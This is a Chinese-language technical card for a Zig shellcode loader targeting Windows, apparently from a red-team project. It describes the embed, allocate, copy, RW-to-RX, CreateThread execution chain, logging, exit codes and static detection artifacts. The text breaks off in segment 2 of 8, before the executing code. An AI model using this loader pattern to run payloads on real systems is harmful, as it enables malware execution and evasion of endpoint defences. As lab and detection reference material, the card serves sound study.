# Zig 版 Shellcode 加载器（R-C2X-190）

语言/运行时：Zig 0.13.0（`std.os.windows`，`zig build-exe`） ｜ 平台与架构：Windows 10/11 x64（目标 `x86_64-windows`） ｜ 依赖与版本：Zig 0.13.0（`zig version` 期望输出 `0.13.0`；0.13 到 0.17 标准库 Win32 接口差异大）、Windows 内置 `kernel32.dll`、`@embedFile` 编译期嵌入；不依赖 MSVC/Windows SDK 或外部 CRT DLL ｜ 前提与权限：已授权隔离靶场或自建测试虚拟机、自备无害测试桩字节（如 `31 C0 C3`）、当前用户运行权限、本地策略允许提交并执行私有页；仅当前进程，不跨进程、不需管理员、不写注册表/服务/计划任务 ｜ 动作：编译期 `@embedFile("<SHELLCODE_BIN>")` → 四层配置合并（`--config`/`CSKF_*`/`./cskf.json`） → `VirtualAlloc(PAGE_READWRITE)` → `@memcpy` → `VirtualProtect(PAGE_EXECUTE_READ)` → `CreateThread` → `WaitForSingleObject(INFINITE)` → 清零/`VirtualFree`；`--selftest` 只读检查长度、摘要前缀与熵 ｜ 占位符：`<SHELLCODE_BIN>`、`<OUT_EXE>`（构建期）；`<CONFIG_FILE>`、`<LOG_LEVEL>`（运行期 D02） ｜ 证据状态：文档核对

## 用途与边界

本卡对应清单行 R-C2X-190，给出一个完整可构建的单文件 Zig 加载器，源文件保存为 `loader.zig`（UTF-8 无 BOM）。程序在自有隔离靶场的当前进程内演示「编译期嵌入 → 分配 RW 私有页 → 复制 → 翻为 RX → 创建本进程线程 → 等待退出 → 清零释放」的 Win32 调用链，并记录 `-O ReleaseSmall -target x86_64-windows -fstrip` 产物可观察的静态特征与运行期日志。输入限定为自备无害测试桩字节，例如 `31 C0 C3`（`xor eax, eax; ret`，线程退出码 0），不提供真实恶意载荷、C2 地址、凭据、密钥、第三方规避步骤或跨进程注入能力。

- 只在自有隔离靶场、自建测试虚拟机或自用测试进程内运行；不打开其他进程句柄，不 patch `ntdll.dll`/EDR 模块，不关闭 ETW/AMSI，不写注册表、服务与计划任务，不伪造签名，不对第三方软件投毒。
- 只存源码与说明，不提交编译产物、样例 `.bin`/`.exe`/`.pdb`。`<SHELLCODE_BIN>` 在构建前替换为工作目录内自备测试壳路径，`<OUT_EXE>` 指向仓库外的本地输出位置。
- `--selftest` 只合并并校验配置、检查编译期嵌入字节长度（1 B–16 MiB）、计算 SHA-256 前 4 字节与字节分布香农熵，再向 `stdout` 输出摘要；不调用 `VirtualAlloc`/`VirtualProtect`/`CreateThread`/`WaitForSingleObject`/`VirtualFree`，不分配可执行页、不创建线程。它不是安全沙箱，输入仍须为自备无害测试桩。
- 运行期只使用 `<CONFIG_FILE>`、`<LOG_LEVEL>` 两个 D02 占位符；`<SHELLCODE_BIN>`、`<OUT_EXE>` 是构建期占位符，不进入运行期 JSON/环境变量合并。占位符、四层注入、JSON Lines 日志字段、退出码 0–4 与错误短码按 [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）；卡头、代码单元与收尾四节按 [数据契约](../../../../../项目文档/数据契约.md)「代码卡」一节；写法与注释按 [写作规范](../../../../../项目文档/写作规范.md)。清单行见 [RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md)；并列的 Go/Rust/Nim 变体见 [Go Shellcode 加载器](../../../../检测响应/免杀与终端规避/代码卡/loader/GoShellcode加载器.md)（R-C2X-42）与 [控制通道与远程任务代码卡 README](../README.md)。
- 证据状态为「文档核对」：源码与 Zig 0.13 标准库签名按官方文档和库内公共约定静态核对，本机未执行 `zig build-exe`、未运行产物、未采集主机事件，不写成「靶场实测」。

## 调用链关键约定与易错点

1. **`@embedFile("<SHELLCODE_BIN>")` 是编译期常量，不是运行期输入**。`@embedFile` 的参数必须是编译期已知的字符串，路径相对 `loader.zig` 所在目录解析，替换占位符时应使用正斜杠或转义后的反斜杠；构建前替换为本地靶场自备测试壳，例如 `./payload/stub.bin`，不写进源码常量区的真实路径会随源码一起进入构建机与产物调试信息。嵌入结果类型为哨兵数组指针 `*const [N:0]u8`，可直接参与切片、`.len` 与 `@memcpy`；字节被放进只读数据节（PE 中通常与 `.rdata` 合并），因此静态扫描会在该节看到一段与普通字符串/常量分布不同的高熵块。`<SHELLCODE_BIN>` 缺失时编译期直接报 `@embedFile` 找不到文件，长度边界（1 B–16 MiB）仍需运行期复核，对应 D02 第 2.4 节 `<SHELLCODE_FILE>` 的上限。

2. **Zig 0.13 `std.os.windows` 的签名与 0.14+/0.17 的差异**。本卡锁定 Zig 0.13.0：`VirtualAlloc(null, len, win.MEM_COMMIT | win.MEM_RESERVE, win.PAGE_READWRITE)` 的第三参是 `DWORD` 标志位，返回 `?LPVOID`，清单行的 `.{ .MEM_COMMIT = true, .MEM_RESERVE = true }` 是改为打包结构标志的新版标准库写法；D02 第 8 节已记录 0.13 到 0.17 标准库与构建接口差异大，因此卡头与 `构建：` 行固定 0.13.0，并用 `zig version` 核对。`VirtualProtect` 的第四参 `lpflOldProtect` 必须指向可写的 `DWORD`（本卡 `var old: win.DWORD = 0;` 传 `&old`），不能传 `null`；返回 `BOOL`（0 为失败）。`CreateThread` 在 x64 下有 6 个参数并返回 `?HANDLE`，入口地址经 `@ptrCast(@alignCast(p))` 转为线程过程指针，`orelse` 分支负责失败归类。`WaitForSingleObject` 返回 `WAIT_EVENT` 枚举，`INFINITE` 为无限等待，正常等待用 `.OBJECT_0` 判定，`.FAILED` 时立刻读取 `GetLastError`。本卡为避免不同版本 `Win32Error` 表示差异，直接 `extern "kernel32" fn GetLastError() callconv(.C) win.DWORD` 取数值；该声明仅适用于 x64（Win64 ABI 与 C ABI 一致），不移植到 32 位目标。

3. **RW→RX 的页权限与分配/释放语义**。`VirtualAlloc` 以 `MEM_COMMIT | MEM_RESERVE` 一次预留并提交，保护为 `PAGE_READWRITE`；页保护以 4 KiB 页粒度生效，即使测试桩只有 3 字节也至少占用一页 `MEM_PRIVATE` 私有页。复制完成后调用 `VirtualProtect(p, sc.len, win.PAGE_EXECUTE_READ, &old)` 翻为只执行/只读页，不保留 RWX；复制前页不可执行、翻转后不可写，自修改/自解码桩若在 RX 页回写自身会触发访问违例，本卡不提供 RWX 模式。清单行未调用 `FlushInstructionCache`：x64 上指令缓存通常与数据缓存一致，且 Win32 契约建议写代码后刷新，若扩展为运行时解密/自修改，应在 `VirtualProtect` 前补 `FlushInstructionCache(GetCurrentProcess(), p, sc.len)` 或等价调用，并另行评估检测面。`VirtualFree(p, 0, win.MEM_RELEASE)` 的 `dwSize` 必须为 0 且地址为分配基址；释放前先把 RX 降回 RW 再清零，避免在只读页上 `memset` 触发访问违例。ACG/HVCI、CFG 或 EDR 策略可能拒绝提交可执行私有页或创建线程，失败面与具体策略有关。

4. **`CreateThread` 创建的是本进程线程，不是远线程**。`CreateThread(null, 0, @ptrCast(@alignCast(p)), null, 0, null)` 默认安全属性、默认栈大小、入口为 RX 页起始地址、无线程参数、创建后立即运行、不写线程 ID。测试桩通过 `ret` 返回到 `BaseThreadInitThunk` 后线程退出，`eax` 成为 `GetExitCodeThread` 可读的 32 位退出码；非零线程退出码只写入 `thread.wait` 日志的 `msg`，不改变加载器主退出码。`WaitForSingleObject(h, win.INFINITE)` 在等待期间阻塞调用线程；**必须在等待返回后再清零并释放代码页**，否则会产生 use-after-free 或访问违例。若等待本身失败（`.FAILED` 或异常状态），线程可能仍在执行，源码只关闭句柄并记 `mem.cleanup_skipped`、不释放页，让进程退出时由内核回收；若测试桩执行非法指令或访问违规，整个进程会异常终止，加载器可能来不及写 `mem.cleanup` 或 `loader.ok`。

5. **四层配置只承载运行期日志级别**。本卡运行时只需 `<CONFIG_FILE>` 与 `<LOG_LEVEL>`：`命令行 --log-level > CSKF_LOG_LEVEL > JSON log_level > 默认 INFO`；配置路径按 `--config > CSKF_CONFIG > ./cskf.json` 解析，显式指定（`--config` 或非空 `CSKF_CONFIG`）但不存在退出 1（`E_ARG`），默认路径缺失记一次 WARN 并继续。JSON 顶层须为 UTF-8 无 BOM 对象，≤1 MiB；语法错误、BOM、非 UTF-8、顶层非对象、重复键退出 3（`E_JSON`）；`log_level` 非字符串退出 3（`E_VERIFY`），字符串或环境变量枚举非法退出 1（`E_ARG`）；未知字段忽略并只记一次数量。源码不把真实路径、令牌或凭据写入常量区，日志仅写 `stderr`，不落盘、不输出载荷内容。

6. **失败码映射与日志脱敏**。进程退出码与日志 `rc` 取 D02 第 5.1 节 `0`–`4`：`0` 成功（`E_OK`），`1` 参数错误（`E_ARG`），`2` 内部/等待类错误（`E_INTERNAL`、`E_TIMEOUT`），`3` 校验失败（`E_JSON`、`E_VERIFY`），`4` 权限不足（`E_PERM`）。Win32 失败立即读取 LastError 数值：`5`（ACCESS_DENIED）、`6`（INVALID_HANDLE）归 `E_PERM`(4)，`87`（INVALID_PARAMETER）归 `E_ARG`(1)，其余（如 `8` NOT_ENOUGH_MEMORY、`1455` COMMITMENT_LIMIT）归 `E_INTERNAL`(2)。日志字段固定 `ts`、`level`、`component`（`zig-loader`）、`event`、`session_id`（`""`）、`task_id`（`""`）、`rc`、`msg`，可选 `err`、`bytes`、`duration_ms`；载荷只记长度、SHA-256 前 8 位十六进制与熵，不打印字节内容或绝对地址。

7. **编译参数与静态特征**。`构建：` 行使用 `zig build-exe loader.zig -O ReleaseSmall -target x86_64-windows -fstrip -femit-bin=<OUT_EXE>`；`-O ReleaseSmall` 关闭优化体积之外的冗余、`-target x86_64-windows` 生成 PE32+、`-fstrip` 去除调试信息与符号表、`-femit-bin` 指定输出；可追加 `-fsingle-threaded` 去掉单线程运行时不需要的线程本地/同步代码以进一步减小体积。静态线索组合为：产物体积小（通常几十 KiB 量级，具体随 Zig 版本与所用标准库调用变化，**写卡时回填**）、`-fstrip` 后符号极少；PE 导入表精简，通常只有 `kernel32.dll` 的少量 Win32 导出（加载链 `VirtualAlloc`/`VirtualProtect`/`CreateThread`/`WaitForSingleObject`/`VirtualFree`/`CloseHandle`/`GetExitCodeThread`/`GetLastError`，以及参数/环境变量/文件解析相关导出），不导入 MSVC/CRT 运行时 DLL；无常规运行时依赖。Zig 标准库中的 panic/断言路径仍可能在 `.rdata` 留下 `zig`/`std` 相关 panic 字符串与 `.zig` 源路径（如标准库文件路径），字符串是否保留及完整清单取决于实际调用与优化，**写卡时回填**；`@embedFile` 使 shellcode 成为 `.rdata` 内一段高熵数据块，可用节熵/字符串扫描定位；未加 `-fstrip` 或保留调试信息构建时，PE 可能含 CodeView/PDB 路径与源码路径，`-fstrip` 后应消失或仅剩极少调试痕迹，需按实际产物核对。

8. **与 Go/Rust/Nim 同族卡片的判读差异**。四张卡都是「分配 → 复制 → 改保护 → 建线程 → 等待」的本进程加载链，差别主要在工具链残留、体积与导入表：

| 编号 | 语言与构建 | 体积与导入表特征 | 典型静态残留 | 与 Zig 卡的判读差异 |
| --- | --- | --- | --- | --- |
| R-C2X-42 | Go 1.22+，`go build -trimpath -ldflags="-s -w -buildid="` | 体积最大（静态运行时 ≥1.5–2 MiB）；IAT 以 Go 运行时导入为主，加载 API 名多在 `.rdata` 明文串 | `go1.xx` 版本串、`runtime.` 字符串、未清空时构建 ID；纯 Go 构建一般无 PDB | 体积与运行时字符串明显，Zig 卡则以小体积与极少导入为特征 |
| R-C2X-188 | Rust stable 1.75+，`windows` crate，`cargo build --release`（`lto=true, strip=true`） | 体积偏大但通常小于 Go；IAT 精简 | `rustc` 版本串与 `/rustc/` 路径、`core::panicking`、`.rdata` 中 `src\main.rs` | Rust panic 与源路径字符串突出；Zig 的线索是 `zig`/`std` panic 与标准库 `.zig` 路径 |
| R-C2X-189 | Nim 2.0+、`winim`、MinGW-w64，`--opt:size --passL:-s` | 含 GC 与标准库，体积大；IAT 含加载 API | 未 strip 的 `NimMain`/`nimFrame`/`nimGC` 符号、`Nim` 版本与编译器路径 | Nim 符号与 MinGW 依赖可见；Zig 不依赖 MinGW 运行时 DLL |
| R-C2X-190（本卡） | Zig 0.13.0，`zig build-exe -O ReleaseSmall -target x86_64-windows -fstrip`（可选 `-fsingle-threaded`） | 体积最小、IAT 最少；`@embedFile` 字节在 `.rdata`/`.rodata` 形成高熵块 | `zig`/`std` panic 字符串与 `.zig` 源路径、未加 `-fstrip` 时的 PDB 路径 | 小体积 + 极少导入 + `.rodata` 高熵块；与 Go 大体积运行时形成明显反差 |

## 配置占位符与日志

四层注入优先级按 D02 第 3.2 节：`命令行参数 > CSKF_* 环境变量 > JSON 配置文件字段 <name> > 编译期默认值`。`<CONFIG_FILE>` 入口按 `--config > CSKF_CONFIG > ./cskf.json` 解析；显式指定但不存在按 `E_ARG`（退出码 1），默认路径不存在只记 WARN 后继续。JSON 顶层须为 UTF-8 无 BOM 对象，语法错误、重复键、顶层非对象按 `E_JSON`（退出码 3），已知字段类型不符按 `E_VERIFY`（退出码 3），未知字段忽略并在 WARN 记一次数量（不打印字段名与值）。`<SHELLCODE_BIN>` 与 `<OUT_EXE>` 是构建期占位符，在编译前由使用者替换为本地隔离靶场路径，不参与运行期合并。

| 占位符 | 类型与默认值 | JSON 字段 | 环境变量 | 命令行参数 | 用途与约束 |
| --- | --- | --- | --- | --- | --- |
| `<SHELLCODE_BIN>` | 构建期 path，无默认（必填） | — | — | — | 替换进 `@embedFile("<SHELLCODE_BIN>")`；指向 1 B–16 MiB 自备无害测试桩，相对 `loader.zig` 目录解析；不写真实来源、不提交 `.bin` |
| `<OUT_EXE>` | 构建期 path，无默认（必填） | — | — | — | 替换进 `-femit-bin=<OUT_EXE>`；指向仓库外本地输出位置，产物不入库 |
| `<CONFIG_FILE>` | path，`./cskf.json` | —（入口） | `CSKF_CONFIG` | `--config` | ≤260 字符，≤1 MiB；显式指定且不存在报 `E_ARG`，默认路径缺失跳过文件层 |
| `<LOG_LEVEL>` | enum，`INFO` | `log_level` | `CSKF_LOG_LEVEL` | `--log-level` | `DEBUG`/`INFO`/`WARN`/`ERROR`；空环境变量视为未设置，非法值归 `E_ARG` |

`--selftest`、`--help` 为本卡命令行开关，不新增尖括号占位符。配置示例只含本卡读取的 `log_level`，不含真实地址、令牌或凭据：

```json
{
  "log_level": "INFO"
}
```

条件：见卡头前提；JSON 顶层为对象时只读取 `log_level`，未知字段忽略并记 `config.unknown_fields`；文件超过 1 MiB、含 UTF-8 BOM、非法 UTF-8、空文件、语法错误、重复键或顶层非对象均退出 3（`E_JSON`），`log_level` 非字符串退出 3（`E_VERIFY`），枚举非法退出 1（`E_ARG`）。

检测/噪声：读取配置只在显式或默认路径存在时产生一次受控文件读取（`CreateFileW`/`ReadFile` 或 Zig 标准库等价调用），不写文件、不联网；`config.load`/`config.loaded`/`config.unknown_fields` 只记层级、状态与数量，不打印配置原文、路径值或键名。

日志写到 `stderr`，每行为 UTF-8 无 BOM 的 JSON Lines，行尾 `\n`，单条 ≤4 KiB；固定字段每行必出，可选字段不适用时省略，不写 `null`。脱敏按 D02 第 4.3 节：载荷只记字节数、SHA-256 前 8 位十六进制与熵；不输出绝对地址、令牌或凭据；错误文本去掉控制字符并截断到 255 字节。

| 字段 | 类型 | 含义 |
| --- | --- | --- |
| `ts` | string | RFC 3339 UTC 毫秒时间戳，带 `Z` |
| `level` | string | `DEBUG`/`INFO`/`WARN`/`ERROR`，按 `<LOG_LEVEL>` 过滤 |
| `component` | string | 固定 `zig-loader` |
| `event` | string | 小写点分事件名，如 `config.load`、`payload.embedded`、`mem.alloc.rw`、`mem.copy`、`mem.protect.rx`、`thread.create`、`thread.wait`、`mem.cleanup`、`loader.ok` |
| `session_id` | string | 固定 `""`（本卡无会话上下文） |
| `task_id` | string | 固定 `""` |
| `rc` | integer | 本条事件结果码，`0`–`4` |
| `msg` | string | 单行短句，≤256 字符 |
| `err` | string | 可选；短码加简短原因，如 `E_ARG: unknown command line argument` |
| `bytes` | integer | 可选；本次事件的载荷/页字节数 |
| `duration_ms` | integer | 可选；本次操作耗时毫秒，非负整数 |

以下 JSONL 行为示例（时间戳、摘要前缀与耗时均为虚构，仅用于字段对齐）：

```jsonl
{"ts":"2026-12-23T08:00:00.010Z","level":"INFO","component":"zig-loader","event":"config.load","session_id":"","task_id":"","rc":0,"msg":"config layer resolved"}
{"ts":"2026-12-23T08:00:00.011Z","level":"INFO","component":"zig-loader","event":"payload.embedded","session_id":"","task_id":"","rc":0,"msg":"embedded payload len=3 sha256[0:8]=9f2c1a7d entropy_milli=1584","bytes":3}
{"ts":"2026-12-23T08:00:00.012Z","level":"INFO","component":"zig-loader","event":"mem.alloc.rw","session_id":"","task_id":"","rc":0,"msg":"MEM_PRIVATE RW page allocated","bytes":3}
{"ts":"2026-12-23T08:00:00.013Z","level":"INFO","component":"zig-loader","event":"mem.copy","session_id":"","task_id":"","rc":0,"msg":"embedded payload copied into RW page","bytes":3}
{"ts":"2026-12-23T08:00:00.014Z","level":"INFO","component":"zig-loader","event":"mem.protect.rx","session_id":"","task_id":"","rc":0,"msg":"page protection changed RW -> RX","bytes":3}
{"ts":"2026-12-23T08:00:00.015Z","level":"INFO","component":"zig-loader","event":"thread.create","session_id":"","task_id":"","rc":0,"msg":"in-process thread created at RX page"}
{"ts":"2026-12-23T08:00:00.032Z","level":"INFO","component":"zig-loader","event":"thread.wait","session_id":"","task_id":"","rc":0,"msg":"thread exited (WAIT_OBJECT_0, exit_code=0)","duration_ms":17}
{"ts":"2026-12-23T08:00:00.033Z","level":"INFO","component":"zig-loader","event":"mem.cleanup","session_id":"","task_id":"","rc":0,"msg":"page zeroed and released","bytes":3}
{"ts":"2026-12-23T08:00:00.034Z","level":"INFO","component":"zig-loader","event":"loader.ok","session_id":"","task_id":"","rc":0,"msg":"shellcode thread finished and memory released"}
```

条件：见卡头前提；日志仅在对应分支真实发生时输出，`--selftest` 只出现 `config.*`、`selftest.payload`、`selftest.ok`，不出现 `mem.alloc.rw`/`thread.create`/`thread.wait`；低级别日志被 `<LOG_LEVEL>` 过滤。

检测/噪声：日志写 `stderr` 属用户态输出，不产生带外系统遥测；事件时间戳可与 Sysmon/ETW 的进程创建与内存页事件对齐；`fatal` 日志在配置/参数/载荷/Win32 失败时输出一条，含 `err` 短码与原因但不含载荷内容与绝对地址。

退出码取 D02 第 5.1 节分类值 `0`–`4`，进程退出码与日志 `rc` 数值一致，短码用 `err` 字符串传递：

| 退出码 | 短码 | 本卡触发条件 |
| --- | --- | --- |
| 0 | `E_OK` | 参数与配置合并通过；`--selftest` 只读检查完成；执行路径等待返回 `.OBJECT_0` 且完成清零/释放（清理 WARN 不改主退出码） |
| 1 | `E_ARG` | 未知参数、缺少参数值、`--log-level`/`CSKF_LOG_LEVEL`/`log_level` 枚举非法、路径长度越界、显式 `--config`/`CSKF_CONFIG` 不存在、嵌入载荷长度不在 1 B–16 MiB、Win32 返回 `87`（INVALID_PARAMETER） |
| 2 | `E_INTERNAL` / `E_TIMEOUT` | `VirtualAlloc`/`VirtualProtect`/`CreateThread`/`VirtualFree` 等其他 Win32 失败、`WaitForSingleObject` 返回 `.FAILED` 或异常状态、内存分配失败、环境变量/配置文件读取的内部错误 |
| 3 | `E_JSON` / `E_VERIFY` | 配置 JSON 语法错误、BOM、非 UTF-8、空文件、超 1 MiB、重复键、顶层非对象、`log_level` 非字符串 |
| 4 | `E_PERM` | 配置文件访问被拒、Win32 返回 `5`（ACCESS_DENIED）或 `6`（INVALID_HANDLE），如 ACG/HVCI 或安全策略拒绝提交可执行私有页、创建线程或改保护 |

构建：先以 `zig version` 确认输出 `0.13.0`；将 `loader.zig` 中的 `<SHELLCODE_BIN>` 替换为本地靶场自备测试壳路径后执行 `zig build-exe loader.zig -O ReleaseSmall -target x86_64-windows -fstrip -femit-bin=<OUT_EXE>`（可追加 `-fsingle-threaded` 进一步减小体积；需要 PDB 对照时另建不加 `-fstrip` 的副本观察，产物与 PDB 均不提交）。

校验：`zig fmt --check loader.zig`；`jq -e . cskf.json`；在隔离靶场运行 `<OUT_EXE> --selftest`，期望退出码 0 且 `stdout` 含 `selftest ok` 与 `no_memory_write=1`，并核对 `stderr` JSONL 可被 `jq -e .` 逐行解析。

## 代码单元

以下 8 段按源码顺序拼合（去掉每段首行「`loader.zig` 第 n/8 段」的段标注注释）即为 `构建：` 命令直接处理的单文件 `loader.zig`。每段只列职责相关的解析、代码块与紧随的 `条件：`、`检测/噪声：` 两行；函数、分支、API 标志与清理路径均已在代码注释中说明。

### 1. 文件说明、常量、错误分类与全局状态

本段定义单文件程序的顶部依赖、编译期嵌入的 `<SHELLCODE_BIN>`、退出码与错误类型、日志级别、运行选项和全局失败细节缓冲。`@embedFile` 在编译期读取自备测试壳，运行期不读取外部载荷；`Options` 只保存运行期可合并字段，`<SHELLCODE_BIN>` 与 `<OUT_EXE>` 不进入运行期配置。失败分类用 `LoaderError` 错误集，短码与原因由后续 `setErr` 写入全局缓冲。

```zig
// loader.zig 第 1/8 段：文件说明、常量、错误分类与全局状态
// 用途：Zig 0.13.0（x86_64-windows）单文件 Shellcode 加载器，仅用于授权隔离靶场与自备无害测试桩。
// 输入：编译期由 <SHELLCODE_BIN> 嵌入的自备字节；运行期由 --config/CSKF_*/./cskf.json 提供日志级别。
// 输出：JSON Lines 日志写入 stderr；--selftest 摘要写 stdout；执行路径创建并等待本进程内线程。
// 约束：不跨进程、不持久化、不联网；不在源码中写入真实地址、令牌、凭据或密钥。
const std = @import("std");
const win = std.os.windows;

// @embedFile 要求编译期常量路径：构建前将 <SHELLCODE_BIN> 替换为本地靶场文件路径，不参与运行期配置注入。
// 嵌入字节在产物中进入只读数据节（PE 中通常与 .rdata 合并）；不生成 .bin 副本。
const sc = @embedFile("<SHELLCODE_BIN>");

// 日志组件名与输入边界按 D02 第 4.1、2.4 节固定；配置上限 1 MiB、载荷上限 16 MiB。
const component_name = "zig-loader";
const default_config_path = "./cskf.json";
const max_config_bytes: usize = 1024 * 1024;
const min_payload_bytes: usize = 1;
const max_payload_bytes: usize = 16 * 1024 * 1024;

// D02 第 5.1 节退出码分类：进程退出码与每条日志的 rc 使用同一组 0–4 数值。
const exit_ok: u8 = 0;
const exit_arg: u8 = 1;
const exit_net_internal: u8 = 2;
const exit_verify: u8 = 3;
const exit_perm: u8 = 4;

// 内部错误集只表示归类；具体短码（E_*）与原因写入下方全局缓冲区，由 main 统一写 fatal 日志。
const LoaderError = error{
    Arg,
    Json,
    Verify,
    Perm,
    Internal,
    Timeout,
    OutOfMemory,
};

// 日志级别与 D02 第 4.1 节枚举一致，数值用于过滤：低于 g_log_level 的事件不输出。
const LogLevel = enum(u8) {
    DEBUG = 0,
    INFO = 1,
    WARN = 2,
    ERROR = 3,
};

// 合并后的运行选项：CLI 开关与日志级别；config_path 与显式标记用于区分「默认缺失」与「显式缺失」。
// <SHELLCODE_BIN>、<OUT_EXE> 是构建期占位符，不进入本结构；<CONFIG_FILE>、<LOG_LEVEL> 走四层合并。
const Options = struct {
    help: bool = false,
    selftest: bool = false,
    config_path: []const u8 = default_config_path,
    config_explicit: bool = false,
    cli_log_level: ?LogLevel = null,
    env_log_level: ?LogLevel = null,
    json_log_level: ?LogLevel = null,
    log_level: LogLevel = .INFO,
    unknown_fields: usize = 0,
    default_config_missing: bool = false,
};

// 错误映射结果：把内部错误标签转成 D02 退出码与短码。
const ErrorInfo = struct {
    code: u8,
    short: []const u8,
};

// 进程为单线程加载器，全局状态不需要锁；g_err_detail 只保存当前失败分支的简短原因（≤255 字节）。
var g_log_level: LogLevel = .INFO;
var g_err_short: []const u8 = "E_INTERNAL";
var g_err_detail: [256]u8 = undefined;
var g_err_detail_len: usize = 0;

// 外部声明 GetLastError 直接取 DWORD：x64 Windows 的 Win32 ABI 与 C ABI 一致，避免不同 Zig 版本 Win32Error 表示差异。
extern "kernel32" fn GetLastError() callconv(.C) win.DWORD;
```

条件：见卡头前提；编译前必须将 `<SHELLCODE_BIN>` 替换为本地自备测试桩路径且文件非空，`@embedFile` 路径缺失会在编译期失败；本段不执行任何 Win32 调用。

检测/噪声：无独立运行时行为；编译期嵌入使测试桩字节成为产物只读数据的一部分，静态扫描可在 `.rdata`/`.rodata` 观察该块，但不产生主机事件。

### 2. 错误细节、日志级别、RFC 3339 时间戳与 JSON Lines 输出

本段实现失败细节缓冲、日志级别解析、JSON 字符串转义、UTC 时间戳格式化与统一日志函数。`setErr` 保存短码与单行原因供 `main` 输出 `fatal`；`emitLog` 按 D02 第 4.1 节字段顺序写 `stderr`，可选字段缺省时省略，写失败不影响主流程。时间戳用整数算法换算公历日期，不依赖本地时区。

```zig
// loader.zig 第 2/8 段：错误细节、日志级别解析、JSON 转义与 RFC 3339 时间戳
// setErr：记录失败短码与原因，返回对应 LoaderError；输入 short 与格式化参数，输出写入全局缓冲区，无失败分支。
// 原因截断到 255 字节并去掉控制字符，避免单条 JSONL 超长或跨行。
fn setErr(err: LoaderError, short: []const u8, comptime fmt: []const u8, args: anytype) LoaderError {
    // 保存短码；CLI/JSON/运行期失败统一由 mapError 转成退出码与 fatal 日志。
    g_err_short = short;
    // 先按格式写入临时缓冲，再截断复制到全局缓冲，保证单行且记录实际长度。
    var tmp: [256]u8 = undefined;
    const written: []const u8 = std.fmt.bufPrint(tmp[0..], fmt, args) catch tmp[0..0];
    var n: usize = 0;
    for (written) |c| {
        // 控制字符替换为空格，防止 JSONL 单行约束被破坏。
        if (n >= g_err_detail.len) break;
        g_err_detail[n] = if (c < 0x20) ' ' else c;
        n += 1;
    }
    g_err_detail_len = n;
    return err;
}

// errDetail：返回最近一次 setErr 记录的原因切片；无输入，空失败时返回空切片。
fn errDetail() []const u8 {
    return g_err_detail[0..g_err_detail_len];
}

// fatalLog：组合短码与原因后输出一条 ERROR 级 fatal 日志；输入退出码、短码与消息，无返回值。
fn fatalLog(code: u8, short: []const u8, msg: []const u8) void {
    // 将 "E_*: 原因" 拼到 320 字节栈缓冲；超长时退化为只写短码。
    var buf: [320]u8 = undefined;
    const combined: []const u8 = std.fmt.bufPrint(buf[0..], "{s}: {s}", .{ short, errDetail() }) catch short;
    emitLog(.ERROR, "fatal", code, msg, combined, null, null);
}

// parseLogLevel：把 DEBUG/INFO/WARN/ERROR 文本映射为枚举；非法值返回 null 由调用方归 E_ARG/E_VERIFY。
fn parseLogLevel(s: []const u8) ?LogLevel {
    if (std.mem.eql(u8, s, "DEBUG")) return .DEBUG;
    if (std.mem.eql(u8, s, "INFO")) return .INFO;
    if (std.mem.eql(u8, s, "WARN")) return .WARN;
    if (std.mem.eql(u8, s, "ERROR")) return .ERROR;
    return null;
}

// writeJsonString：向 writer 输出带双引号的 JSON 字符串，转义引号、反斜杠与控制字符；无返回值，写失败按流错误传播。
fn writeJsonString(w: anytype, s: []const u8) !void {
    try w.writeByte('"');
    for (s) |c| {
        switch (c) {
            // JSON 必须转义的 5 个短转义与其余 C0 控制字符统一走 \u00XX。
            '"' => try w.writeAll("\\\""),
            '\\' => try w.writeAll("\\\\"),
            '\n' => try w.writeAll("\\n"),
            '\r' => try w.writeAll("\\r"),
            '\t' => try w.writeAll("\\t"),
            0...0x1f => try w.print("\\u{x:0>4}", .{c}),
            else => try w.writeByte(c),
        }
    }
    try w.writeByte('"');
}

// CivilDate：UTC 日历日期中间结构，供时间戳格式化使用。
const CivilDate = struct {
    year: i64,
    month: u32,
    day: u32,
};

// civilFromDays：把 1970-01-01 起的天数换算为公历日期（Howard Hinnant 算法）；输入天偏移，返回年月日。
fn civilFromDays(days_since_epoch: i64) CivilDate {
    // 以 0000-03-01 为纪元起点，era 为 400 年周期序号，doe 为周期内天数。
    const z = days_since_epoch + 719468;
    const era = @divFloor(z, 146097);
    const doe = z - era * 146097;
    // 估算年内天数 yoe，再把 3 月起的月长交替折算到实际月份。
    const yoe = @divFloor(doe - @divFloor(doe, 1460) + @divFloor(doe, 36524) - @divFloor(doe, 146096), 365);
    const y = yoe + era * 400;
    const doy = doe - (365 * yoe + @divFloor(yoe, 4) - @divFloor(yoe, 100));
    const mp = @divFloor(5 * doy + 2, 153);
    const d = doy - @divFloor(153 * mp + 2, 5) + 1;
    const m = if (mp < 10) mp + 3 else mp - 9;
    // 公历年份在 1、2 月仍属于前一纪元年，需要加 1。
    const yy = if (m <= 2) y + 1 else y;
    return .{ .year = yy, .month = @intCast(m), .day = @intCast(d) };
}

// formatTimestamp：把毫秒时间戳格式化为 RFC 3339 UTC 毫秒串 YYYY-MM-DDTHH:MM:SS.mmmZ；输入输出缓冲，返回切片。
fn formatTimestamp(buf: *[24]u8, ms: i64) []const u8 {
    // 向下取整拆分秒与毫秒，避免负时间截断方向不一致；靶场中均为当前 UTC 时间。
    const secs = @divFloor(ms, 1000);
    const millis: u32 = @intCast(@mod(ms, 1000));
    const days = @divFloor(secs, 86400);
    const sod: u32 = @intCast(@mod(secs, 86400));
    const date = civilFromDays(days);
    // 当天秒数再拆为时、分、秒。
    const hh = sod / 3600;
    const mm = (sod % 3600) / 60;
    const ss = sod % 60;
    // bufPrint 失败仅在 24 字节缓冲不足时发生，此时退回固定纪元时间。
    return std.fmt.bufPrint(buf[0..], "{d:0>4}-{d:0>2}-{d:0>2}T{d:0>2}:{d:0>2}:{d:0>2}.{d:0>3}Z", .{
        date.year, date.month, date.day, hh, mm, ss, millis,
    }) catch "1970-01-01T00:00:00.000Z";
}

// emitLog：按 D02 第 4.1 节输出单行 JSONL 到 stderr；level 低于全局阈值时直接返回，写失败静默忽略。
// 输入：事件名、rc、msg、可选 err/bytes/duration_ms；固定字段每行必出，可选字段缺省时省略。
fn emitLog(level: LogLevel, event: []const u8, rc: u8, msg: []const u8, err_text: ?[]const u8, bytes: ?usize, duration_ms: ?i64) void {
    // 级别过滤在序列化前完成，避免无谓格式化；DEBUG 仅排查时开启。
    if (@intFromEnum(level) < @intFromEnum(g_log_level)) return;
